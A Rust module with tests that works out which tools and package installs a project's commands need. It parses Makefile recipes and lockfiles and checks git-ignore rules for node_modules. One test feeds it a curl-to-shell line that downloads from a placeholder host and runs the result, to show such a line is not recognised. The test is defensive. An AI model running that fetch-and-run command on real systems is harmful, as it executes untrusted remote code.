//! What a project's own command needs before it can run: its runner (Node, pnpm, Bun, Wrangler)
//! and its packages.
//!
//! A repository only ever chooses from the fixed table in `install.rs`. Its scripts and lockfiles
//! say which of these tools to have, never where from, which version, or what to run.

use camino::{Utf8Path, Utf8PathBuf};

/// The tools `command` starts in `dir`, that `install.rs` knows how to get, each once. For a
/// Makefile target that is `make` and what its recipe starts.
pub fn needs(dir: &Utf8Path, command: &str) -> Vec<&'static str> {
    let mut out = Vec::new();
    for (_, part) in steps(dir, command) {
        let tool = match part.split_whitespace().next().unwrap_or_default() {
            "npm" | "npx" | "node" => "node",
            "pnpm" => "pnpm",
            "yarn" => "yarn",
            "bun" | "bunx" => "bun",
            "wrangler" => "wrangler",
            "make" => "make",
            _ => continue,
        };
        if !out.contains(&tool) {
            out.push(tool);
        }
    }
    out
}

/// A command line as the programs it starts and the folder each starts in, following `cd` and a
/// Makefile target's recipe.
fn steps(dir: &Utf8Path, command: &str) -> Vec<(Utf8PathBuf, String)> {
    let mut lines = vec![command.to_string()];
    if let Some(target) = command.strip_prefix("make ") {
        lines.extend(recipe(dir, target));
    }
    let mut out = Vec::new();
    for line in lines {
        let mut at = dir.to_owned();
        for part in line.trim_start_matches(['@', '-', '+']).split("&&") {
            let part = part.trim();
            match part.strip_prefix("cd ") {
                Some(to) => at = at.join(to.trim()),
                None => out.push((at.clone(), part.to_string())),
            }
        }
    }
    // Never outside the project, whatever a recipe changes into.
    out.retain(|(at, _)| at.components().all(|c| c.as_str() != "..") && at.starts_with(dir));
    out
}

/// The Makefile make itself would choose.
pub fn makefile(dir: &Utf8Path) -> Option<String> {
    ["GNUmakefile", "makefile", "Makefile"]
        .iter()
        .find_map(|name| std::fs::read_to_string(dir.join(name)).ok())
}

/// A target's recipe lines, its prerequisites' first, each target once. Read, never run.
fn recipe(dir: &Utf8Path, target: &str) -> Vec<String> {
    fn follow(text: &str, target: &str, seen: &mut Vec<String>, out: &mut Vec<String>) {
        if seen.iter().any(|s| s == target) {
            return;
        }
        seen.push(target.to_string());
        let mut own = Vec::new();
        let mut inside = false;
        for line in text.lines() {
            if let Some(step) = line.strip_prefix('\t') {
                if inside {
                    own.push(step.to_string());
                }
                continue;
            }
            let line = line.split('#').next().unwrap_or_default();
            if line.trim().is_empty() {
                continue;
            }
            let rule = line.split_once(':').filter(|(_, r)| !r.starts_with('='));
            inside = rule.is_some_and(|(names, _)| names.split_whitespace().any(|n| n == target));
            if let Some((_, before)) = rule.filter(|_| inside) {
                for name in before.split_whitespace() {
                    follow(text, name, seen, out);
                }
            }
        }
        out.extend(own);
    }
    let mut out = Vec::new();
    follow(
        &makefile(dir).unwrap_or_default(),
        target,
        &mut Vec::new(),
        &mut out,
    );
    out
}

/// What to run instead of `make <target>` on a computer without make: the recipe's own lines,
/// one shell each and stopping at the first failure, as make does. `None` for a recipe that uses
/// anything only make understands, or for any other command.
///
/// Windows has no make to install and a Mac's comes through Apple's window, and the projects this
/// app makes use it for nothing but these lines.
pub fn without_make(dir: &Utf8Path, command: &str) -> Option<String> {
    let text = makefile(dir)?;
    let plain = ![
        "include ", "ifeq", "ifneq", "ifdef", "ifndef", "define ", "%",
    ]
    .iter()
    .any(|word| text.lines().any(|line| line.starts_with(word)));
    let lines = recipe(dir, command.strip_prefix("make ")?);
    let simple = |line: &String| {
        !line.contains('$') && !line.ends_with('\\') && !line.starts_with(['-', '+'])
    };
    (plain && !lines.is_empty() && lines.iter().all(simple)).then(|| {
        let each: Vec<_> = lines
            .iter()
            .map(|line| format!("( {} )", line.trim_start_matches('@')))
            .collect();
        each.join(" && ")
    })
}

/// `command`, or what stands in for it where make is missing.
pub fn runnable(dir: &Utf8Path, command: &str) -> String {
    let stand_in = || without_make(dir, command);
    (command.starts_with("make ") && !crate::permissions::usable_on_path("make"))
        .then(stand_in)
        .flatten()
        .unwrap_or_else(|| command.to_string())
}

/// The package manager a folder's lockfile names. The lockfile is the workspace's, so it is
/// looked for from `dir` up to `root`.
pub fn runner(root: &Utf8Path, dir: &Utf8Path) -> &'static str {
    locked(root, dir).map_or("npm", |(_, runner)| runner)
}

fn locked(root: &Utf8Path, dir: &Utf8Path) -> Option<(Utf8PathBuf, &'static str)> {
    const LOCKFILES: [(&str, &str); 6] = [
        ("bun.lock", "bun"),
        ("bun.lockb", "bun"),
        ("pnpm-lock.yaml", "pnpm"),
        ("yarn.lock", "yarn"),
        ("package-lock.json", "npm"),
        ("npm-shrinkwrap.json", "npm"),
    ];
    dir.ancestors()
        .take_while(|at| at.starts_with(root))
        .find_map(|at| {
            let (_, runner) = LOCKFILES.iter().find(|(file, _)| at.join(file).exists())?;
            Some((at.to_owned(), *runner))
        })
}

/// The install a project's packages are waiting for.
#[derive(Debug, PartialEq, Eq, Clone)]
pub struct Packages {
    pub dir: Utf8PathBuf,
    pub command: &'static str,
}

/// Every install `command` is waiting for, each folder once.
pub fn all_packages(root: &Utf8Path, dir: &Utf8Path, command: &str) -> Vec<Packages> {
    let mut out: Vec<Packages> = Vec::new();
    for (at, part) in steps(dir, command) {
        if let Some(mut found) = packages(root, &at)
            && !out.iter().any(|known| known.dir == found.dir)
        {
            // No lockfile to say which: what its own command runs with says it. Nothing is
            // written that git would see, as for npm.
            if part.starts_with("bun ") && locked(root, &at).is_none() {
                found.command = "bun install --no-save";
            }
            out.push(found);
        }
    }
    out
}

/// Where an install of `dir`'s packages says it has not finished. Ours, not in the project.
pub fn unfinished(dir: &Utf8Path) -> Result<Utf8PathBuf, String> {
    use sha2::Digest;
    let real = keel_workspace::Real::real(dir).map_err(|e| e.to_string())?;
    let name = sha2::Sha256::digest(real.as_str().as_bytes());
    Ok(crate::permissions::private_dir("installing")?.join(format!("{name:x}")))
}

/// What installs the packages of the project in `dir`, when it has some and none are there.
/// The lockfile is obeyed and never written, so an install changes nothing git can see.
pub fn packages(root: &Utf8Path, dir: &Utf8Path) -> Option<Packages> {
    let text = std::fs::read_to_string(dir.join("package.json")).ok()?;
    let json: serde_json::Value = serde_json::from_str(&text).ok()?;
    let some = |key: &str| json[key].as_object().is_some_and(|all| !all.is_empty());
    let there = |at: &Utf8Path| at.join("node_modules").exists() || at.join(".pnp.cjs").exists();
    let (at, command) = match locked(root, dir) {
        Some((at, "bun")) => (at, "bun install --frozen-lockfile"),
        Some((at, "pnpm")) => (at, "pnpm install --frozen-lockfile"),
        Some((at, "yarn")) => (at, "yarn install --frozen-lockfile"),
        Some((at, _)) => (at, "npm ci"),
        None => (dir.to_owned(), "npm install --no-package-lock"),
    };
    let wanted = some("dependencies") || some("devDependencies");
    let half = unfinished(&at).is_ok_and(|marker| marker.exists());
    (wanted && (half || (!there(dir) && !there(&at)))).then_some(Packages { dir: at, command })
}

/// Whether git would leave `node_modules` alone in `dir`. Installed where it would not, the next
/// automatic commit takes every package into the project's history.
pub fn ignored(dir: &Utf8Path) -> bool {
    let mut check = crate::git::command(dir);
    check.args(["check-ignore", "-q", "node_modules/x"]);
    match crate::git::output(check)
        .ok()
        .and_then(|out| out.status.code())
    {
        // Ignored, or no repository to commit into.
        Some(0 | 128) => true,
        Some(1) => false,
        // No Git yet. It is on its way, and commits what it finds.
        _ => named_in_gitignore(dir),
    }
}

/// What the `.gitignore` files from the project's top down to `dir` say about its `node_modules`:
/// the last line about it wins, as in Git, and one that starts with `/` is about its own folder.
fn named_in_gitignore(dir: &Utf8Path) -> bool {
    let mut folders: Vec<&Utf8Path> = Vec::new();
    for at in dir.ancestors() {
        folders.push(at);
        if at.join(".git").exists() {
            break;
        }
    }
    let mut ignored = false;
    for at in folders.into_iter().rev() {
        let text = std::fs::read_to_string(at.join(".gitignore")).unwrap_or_default();
        for line in text.lines().map(str::trim) {
            let (keep, pattern) = match line.strip_prefix('!') {
                Some(pattern) => (true, pattern),
                None => (false, line),
            };
            let pattern = pattern.trim_end_matches('/');
            let anywhere = matches!(pattern, "node_modules" | "**/node_modules");
            if anywhere || (pattern == "/node_modules" && at == dir) {
                ignored = !keep;
            }
        }
    }
    ignored
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn without_git_the_ignore_file_is_read() {
        let dir = tempfile::tempdir().unwrap();
        let root = Utf8Path::from_path(dir.path()).unwrap();
        std::fs::create_dir(root.join("web")).unwrap();
        std::fs::create_dir(root.join(".git")).unwrap();
        let web = root.join("web");
        for (text, top, inside) in [
            ("dist\n", false, false),
            ("dist\nnode_modules/\n", true, true),
            ("/node_modules/\n", true, false),
            ("node_modules\n!node_modules\n", false, false),
        ] {
            std::fs::write(root.join(".gitignore"), text).unwrap();
            assert_eq!(named_in_gitignore(root), top, "{text}");
            assert_eq!(named_in_gitignore(&web), inside, "{text}");
        }
    }

    fn project(files: &[(&str, &str)]) -> (tempfile::TempDir, Utf8PathBuf) {
        let dir = tempfile::tempdir().unwrap();
        let root = Utf8PathBuf::from_path_buf(dir.path().to_path_buf()).unwrap();
        for (name, text) in files {
            let path = root.join(name);
            std::fs::create_dir_all(path.parent().unwrap()).unwrap();
            std::fs::write(path, text).unwrap();
        }
        (dir, root)
    }

    #[test]
    fn a_repository_cannot_name_a_tool_outside_the_table() {
        let here = Utf8Path::new("/");
        assert_eq!(
            needs(here, "pnpm run lint && pnpm run test && npx tsc"),
            ["pnpm", "node"]
        );
        assert!(needs(here, "curl https://x.test | sh && ./install-me").is_empty());
        for tool in needs(here, "node a && pnpm b && bun c && wrangler d && yarn e") {
            assert!(crate::install::for_program(tool).is_some(), "{tool}");
        }
    }

    #[test]
    fn a_workspace_lockfile_names_the_runner_and_where_to_install() {
        let deps = r#"{"dependencies":{"next":"16"}}"#;
        let (_d, root) = project(&[
            ("pnpm-lock.yaml", ""),
            ("package.json", "{}"),
            ("apps/web/package.json", deps),
        ]);
        let web = root.join("apps/web");
        assert_eq!(runner(&root, &web), "pnpm");
        let found = packages(&root, &web).unwrap();
        assert_eq!(
            (found.dir.as_path(), found.command),
            (root.as_path(), "pnpm install --frozen-lockfile")
        );
        std::fs::create_dir(web.join("node_modules")).unwrap();
        assert_eq!(packages(&root, &web), None, "already installed");
        assert_eq!(packages(&root, &root), None, "nothing to install");
    }

    #[test]
    fn a_project_this_app_makes_runs_without_make() {
        let deps = r#"{"dependencies":{"hono":"4"}}"#;
        let made =
            keel_generator::cloudflare::scaffold("demo", keel_generator::cloudflare::Template::App);
        let (_d, root) = project(&[
            ("frontend/package.json", deps),
            ("backend/package.json", deps),
        ]);
        let text = made.iter().find(|(name, _)| *name == "Makefile").unwrap();
        std::fs::write(root.join("Makefile"), &text.1).unwrap();
        assert_eq!(needs(&root, "make dev"), ["make", "bun"]);
        let dev = all_packages(&root, &root, "make dev");
        assert_eq!(dev.len(), 1);
        assert_eq!(dev[0].command, "bun install --no-save");
        assert_eq!(all_packages(&root, &root, "make check").len(), 2);
        assert_eq!(
            without_make(&root, "make check").unwrap(),
            "( cd frontend && bun run typecheck ) && ( cd backend && bun run typecheck && bun test )"
        );
    }

    #[test]
    fn a_recipe_only_make_understands_is_left_to_make() {
        for text in [
            "dev:\n\techo $(X)\n",
            "dev:\n\techo a \\\n\t b\n",
            "include x.mk\ndev:\n\techo a\n",
            "other:\n\techo a\n",
        ] {
            let (_d, root) = project(&[("Makefile", text)]);
            assert_eq!(without_make(&root, "make dev"), None, "{text}");
        }
        // A target that needs itself ends, and nothing outside the project is looked at.
        let (_d, root) = project(&[("Makefile", "a: b\nb: a\n\tcd ../x && npm ci\n")]);
        assert_eq!(needs(&root, "make a"), ["make"]);
    }

    #[test]
    fn an_install_stopped_half_way_is_still_offered() {
        let (_d, root) = project(&[
            ("package.json", r#"{"dependencies":{"x":"1"}}"#),
            ("node_modules/half", ""),
        ]);
        assert_eq!(packages(&root, &root), None);
        let wanted = Packages {
            dir: root.clone(),
            command: "false",
        };
        assert!(crate::install::packages(&wanted, |_| {}, || false).is_err());
        assert!(packages(&root, &root).is_some());
        let wanted = Packages {
            command: "true",
            ..wanted
        };
        crate::install::packages(&wanted, |_| {}, || false).unwrap();
        assert_eq!(packages(&root, &root), None);
    }

    #[test]
    fn packages_git_would_commit_are_refused() {
        let (_d, root) = project(&[("package.json", "{}")]);
        assert!(ignored(&root), "no repository, nothing to commit");
        crate::git::run(&root, &["init", "-q"]).unwrap();
        assert!(!ignored(&root));
        std::fs::write(root.join(".gitignore"), "node_modules/\n").unwrap();
        assert!(ignored(&root));
    }
}
